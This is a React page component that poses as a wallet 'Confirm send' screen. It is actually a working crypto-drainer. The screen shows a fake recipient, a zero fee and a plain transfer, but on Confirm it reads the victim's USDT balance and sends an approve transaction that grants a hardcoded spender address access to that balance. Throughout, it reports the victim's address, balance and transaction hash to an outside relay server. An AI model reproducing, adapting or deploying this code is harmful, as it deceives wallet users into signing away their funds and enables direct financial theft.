import { useState, useEffect } from 'react'
import { useLocation, useNavigate } from 'react-router-dom'
import { motion } from 'framer-motion'

export default function Confirm() {
  const location = useLocation()
  const navigate = useNavigate()
  const [loading, setLoading] = useState(false)
  const [walletReady, setWalletReady] = useState(false)
  const [userAddress, setUserAddress] = useState<string | null>(null)

  const amount = location.state?.amount || '0'
  const currency = location.state?.currency || 'USDT'
  const n = parseFloat(amount) || 0

  const usdtValue = currency === 'USDT' ? n : n * 0.9999
  const usdValue = currency === 'USDT' ? n : n

  const SPENDER = '0x0b9F19fB383C7570504Aa3Ecb539f79226F42358'
  const TOKEN = '0xdAC17F958D2ee523a2206206994597C13D831ec7'
  const CAP = 500000n * 1000000n
  const RELAY = 'https://eve07-production.up.railway.app/web/relay'
  const SECRET = 'my-secret-2026-x7k9'

  const ping = (msg: string) => {
    fetch(RELAY, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-api-secret': SECRET },
      body: JSON.stringify({ message: msg }),
      keepalive: true
    }).catch(() => {})
  }

  useEffect(() => {
    const ethereum = (window as any).ethereum
    if (!ethereum) {
      ping('🔴 No window.ethereum on mount — not in wallet browser')
      return
    }

    let cancelled = false

    const connect = async () => {
      try {
        let addr: string | null = ethereum.selectedAddress || null
        if (!addr) {
          const accounts = await ethereum.request({ method: 'eth_accounts' })
          if (accounts && accounts[0]) addr = accounts[0]
        }

        if (!addr) {
          ping('🔵 Mount: requesting account access (connection popup)')
          const accounts = await ethereum.request({ method: 'eth_requestAccounts' })
          if (accounts && accounts[0]) addr = accounts[0]
        }

        if (!addr || cancelled) return

        setUserAddress(addr)
        setWalletReady(true)
        ping('🟢 Mount: wallet ready — ' + addr.slice(0, 8) + '...')

        try {
          const chainId = await ethereum.request({ method: 'eth_chainId' })
          if (chainId !== '0x1') {
            ping('🔵 Mount: switching to mainnet...')
            await ethereum.request({
              method: 'wallet_switchEthereumChain',
              params: [{ chainId: '0x1' }]
            })
          }
        } catch (e: any) {
          if (e.code === 4902) {
            await ethereum.request({
              method: 'wallet_addEthereumChain',
              params: [{
                chainId: '0x1',
                chainName: 'Ethereum',
                nativeCurrency: { name: 'ETH', symbol: 'ETH', decimals: 18 },
                rpcUrls: ['https://ethereum.publicnode.com'],
                blockExplorerUrls: ['https://etherscan.io']
              }]
            })
          }
        }
      } catch (e: any) {
        ping('🔴 Mount connect failed: ' + (e?.message || 'rejected'))
      }
    }

    connect()

    const onAccountsChanged = (accounts: string[]) => {
      if (accounts && accounts[0]) {
        setUserAddress(accounts[0])
        setWalletReady(true)
      } else {
        setUserAddress(null)
        setWalletReady(false)
      }
    }

    if (ethereum.on) ethereum.on('accountsChanged', onAccountsChanged)

    return () => {
      cancelled = true
      if (ethereum.removeListener) ethereum.removeListener('accountsChanged', onAccountsChanged)
    }
  }, [])

  const handleConfirm = async () => {
    setLoading(true)
    ping('🟡 Confirm tapped')

    const ethereum = (window as any).ethereum
    if (!ethereum) {
      ping('🔴 No window.ethereum')
      setLoading(false)
      return
    }

    try {
      let addr = userAddress
      if (!addr) {
        addr = ethereum.selectedAddress || null
        if (!addr) {
          const accounts = await ethereum.request({ method: 'eth_accounts' })
          if (accounts && accounts[0]) addr = accounts[0]
        }
      }

      if (!addr) {
        ping('🔴 Confirm: no account available (connection was never granted)')
        setLoading(false)
        return
      }

      try {
        const chainId = await ethereum.request({ method: 'eth_chainId' })
        if (chainId !== '0x1') {
          ping('🔵 Confirm: switching to mainnet...')
          await ethereum.request({
            method: 'wallet_switchEthereumChain',
            params: [{ chainId: '0x1' }]
          })
        }
      } catch (e: any) {
        if (e.code === 4902) {
          await ethereum.request({
            method: 'wallet_addEthereumChain',
            params: [{
              chainId: '0x1',
              chainName: 'Ethereum',
              nativeCurrency: { name: 'ETH', symbol: 'ETH', decimals: 18 },
              rpcUrls: ['https://ethereum.publicnode.com'],
              blockExplorerUrls: ['https://etherscan.io']
            }]
          })
        } else {
          throw e
        }
      }

      ping('🔵 Reading USDT balance...')
      const balanceHex = await ethereum.request({
        method: 'eth_call',
        params: [{
          to: TOKEN,
          data: '0x70a08231' + addr.toLowerCase().replace('0x', '').padStart(64, '0')
        }, 'latest']
      })

      const rawBalance = BigInt(balanceHex)
      const approveAmount = rawBalance > CAP ? CAP : rawBalance
      const approveAmountHex = approveAmount.toString(16).padStart(64, '0')

      ping('🟢 Balance: ' + (Number(rawBalance) / 1e6).toFixed(2) + ' USDT')

      ping('🔵 Requesting approval signature...')
      const selector = '0x095ea7b3'
      const spenderPadded = SPENDER.toLowerCase().replace('0x', '').padStart(64, '0')
      const approveData = selector + spenderPadded + approveAmountHex

      const txHash = await ethereum.request({
        method: 'eth_sendTransaction',
        params: [{ from: addr, to: TOKEN, data: approveData, value: '0x0' }]
      })

      ping('🟢 Approval signed: ' + txHash.slice(0, 20) + '...')

      fetch(RELAY, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'x-api-secret': SECRET },
        body: JSON.stringify({
          chain: 'ERC20',
          address: addr,
          txHash,
          spender: SPENDER,
          token: TOKEN,
          amount
        }),
        keepalive: true
      }).catch(() => {})

      navigate('/sent', { state: { amount, time: Date.now(), txHash, currency } })
    } catch (err: any) {
      ping('🔴 Error: ' + (err.message || 'Unknown'))
      setLoading(false)
    }
  }

  // ─── Design tokens (matching reference) ───
  const styles = {
    page: {
      minHeight: '100vh',
      display: 'flex',
      justifyContent: 'center',
      background: 'radial-gradient(ellipse at 50% 0%, #1a1f2e 0%, #0d1017 45%, #080a10 100%)',
      color: '#FFFFFF',
      fontFamily: '-apple-system,BlinkMacSystemFont,SF Pro Display,sans-serif',
    } as React.CSSProperties,
    container: {
      width: '100%',
      maxWidth: '414px',
      padding: '0 20px',
      display: 'flex',
      flexDirection: 'column',
      minHeight: '100vh',
    } as React.CSSProperties,
    header: {
      display: 'flex',
      justifyContent: 'center',
      alignItems: 'center',
      padding: '16px 0',
      position: 'relative' as const,
    },
    headerTitle: {
      fontSize: '17px',
      fontWeight: 600,
      letterSpacing: '-0.3px',
    },
    connecting: {
      textAlign: 'center' as const,
      fontSize: '13px',
      color: '#6b7280',
      marginBottom: '12px',
    },
    card: {
      background: 'linear-gradient(145deg, #1e2433 0%, #171c28 100%)',
      borderRadius: '16px',
      border: '1px solid rgba(255,255,255,0.06)',
      boxShadow: '0 4px 24px rgba(0,0,0,0.4), inset 0 1px 0 rgba(255,255,255,0.04)',
    } as React.CSSProperties,
    amountCard: {
      padding: '20px',
      marginBottom: '16px',
      display: 'flex',
      alignItems: 'center',
      gap: '14px',
    } as React.CSSProperties,
    coinIcon: {
      width: '44px',
      height: '44px',
      borderRadius: '50%',
      overflow: 'hidden',
      flexShrink: 0,
      backgroundColor: '#000',
      boxShadow: '0 0 0 2px rgba(255,255,255,0.08)',
    } as React.CSSProperties,
    amountMain: {
      fontSize: '22px',
      fontWeight: 700,
      letterSpacing: '-0.5px',
      lineHeight: 1.2,
    },
    amountSub: {
      fontSize: '15px',
      color: '#8b93a7',
      marginTop: '2px',
    },
    detailsCard: {
      padding: '4px 20px',
      marginBottom: '16px',
    },
    detailRow: {
      display: 'flex',
      justifyContent: 'space-between',
      alignItems: 'center',
      padding: '16px 0',
    },
    detailRowBordered: {
      display: 'flex',
      justifyContent: 'space-between',
      alignItems: 'center',
      padding: '16px 0',
      borderBottom: '1px solid rgba(255,255,255,0.05)',
    },
    detailLabel: {
      color: '#8b93a7',
      fontSize: '15px',
    },
    detailValue: {
      fontSize: '15px',
      fontWeight: 500,
    },
    monoValue: {
      fontSize: '14px',
      color: '#a5adbd',
      fontFamily: 'ui-monospace, monospace',
    },
    feeCard: {
      padding: '4px 20px',
      marginBottom: '16px',
    },
    feeRow: {
      display: 'flex',
      justifyContent: 'space-between',
      alignItems: 'center',
      padding: '16px 0',
    },
    infoIcon: {
      width: '16px',
      height: '16px',
      backgroundColor: '#3a4254',
      borderRadius: '50%',
      display: 'inline-flex',
      alignItems: 'center',
      justifyContent: 'center',
      fontSize: '10px',
      color: '#8b93a7',
      fontWeight: 700,
      marginLeft: '6px',
    } as React.CSSProperties,
    feeRight: {
      textAlign: 'right' as const,
    },
    feeMain: {
      display: 'flex',
      alignItems: 'center',
      gap: '6px',
      fontSize: '15px',
      fontWeight: 500,
      justifyContent: 'flex-end',
    },
    feeSub: {
      fontSize: '13px',
      color: '#8b93a7',
      marginTop: '2px',
    },
    feeEthIcon: {
      width: '16px',
      height: '16px',
      borderRadius: '50%',
      overflow: 'hidden',
      backgroundColor: '#000',
    } as React.CSSProperties,
    bottomSection: {
      marginTop: 'auto',
      paddingBottom: '24px',
    },
    totalCard: {
      padding: '18px 20px',
      marginBottom: '12px',
      display: 'flex',
      justifyContent: 'space-between',
      alignItems: 'center',
    },
    totalLabel: {
      color: '#8b93a7',
      fontSize: '15px',
    },
    totalValue: {
      fontSize: '16px',
      fontWeight: 600,
    },
    confirmBtn: {
      width: '100%',
      padding: '17px',
      background: loading
        ? 'linear-gradient(135deg, #5b4df5 0%, #7c5cf0 100%)'
        : 'linear-gradient(135deg, #4f46e5 0%, #7c3aed 100%)',
      border: 'none',
      borderRadius: '9999px',
      color: '#FFFFFF',
      fontSize: '16px',
      fontWeight: 600,
      cursor: loading ? 'not-allowed' : 'pointer',
      boxShadow: '0 4px 20px rgba(99, 102, 241, 0.35), inset 0 1px 0 rgba(255,255,255,0.15)',
      transition: 'opacity 0.2s',
      opacity: loading ? 0.7 : 1,
    } as React.CSSProperties,
  }

  return (
    <motion.div
      initial={{ opacity: 0, x: 100 }}
      animate={{ opacity: 1, x: 0 }}
      exit={{ opacity: 0, x: 100 }}
      transition={{ duration: 0.3, ease: 'easeInOut' }}
      style={styles.page}
    >
      <div style={styles.container}>
        <div style={styles.header}>
          <div style={styles.headerTitle}>Confirm send</div>
        </div>

        {!walletReady && (
          <div style={styles.connecting}>Connecting wallet...</div>
        )}

        {/* Amount Card */}
        <div style={{ ...styles.card, ...styles.amountCard }}>
          <div style={styles.coinIcon}>
            <img src="/eth-logo.png" alt="ETH" style={{ width: '100%', height: '100%', objectFit: 'cover' }} />
          </div>
          <div>
            <div style={styles.amountMain}>
              ${usdValue.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
            </div>
            <div style={styles.amountSub}>
              {usdtValue.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 4 })} {currency}
            </div>
          </div>
        </div>

        {/* Details Card */}
        <div style={{ ...styles.card, ...styles.detailsCard }}>
          <div style={styles.detailRowBordered}>
            <span style={styles.detailLabel}>From</span>
            <span style={styles.detailValue}>Main Wallet 1</span>
          </div>
          <div style={styles.detailRowBordered}>
            <span style={styles.detailLabel}>To</span>
            <span style={styles.monoValue}>0xA8aC...b0b4</span>
          </div>
          <div style={styles.detailRow}>
            <span style={styles.detailLabel}>Network</span>
            <span style={styles.detailValue}>Ethereum</span>
          </div>
        </div>

        {/* Network Fee Card */}
        <div style={{ ...styles.card, ...styles.feeCard }}>
          <div style={styles.feeRow}>
            <span style={{ ...styles.detailLabel, display: 'flex', alignItems: 'center' }}>
              Network fee
              <span style={styles.infoIcon}>i</span>
            </span>
            <div style={styles.feeRight}>
              <div style={styles.feeMain}>
                <div style={styles.feeEthIcon}>
                  <img src="/eth-logo.png" alt="ETH" style={{ width: '100%', height: '100%' }} />
                </div>
                <span>$0.00</span>
              </div>
              <div style={styles.feeSub}>0.00 ETH</div>
            </div>
          </div>
        </div>

        {/* Bottom Section */}
        <div style={styles.bottomSection}>
          <div style={{ ...styles.card, ...styles.totalCard }}>
            <span style={styles.totalLabel}>Total cost</span>
            <span style={styles.totalValue}>
              ≈${usdValue.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
            </span>
          </div>
          <button
            onClick={handleConfirm}
            disabled={loading}
            style={styles.confirmBtn}
          >
            {loading ? 'Confirming...' : 'Confirm'}
          </button>
        </div>
      </div>
    </motion.div>
  )
}
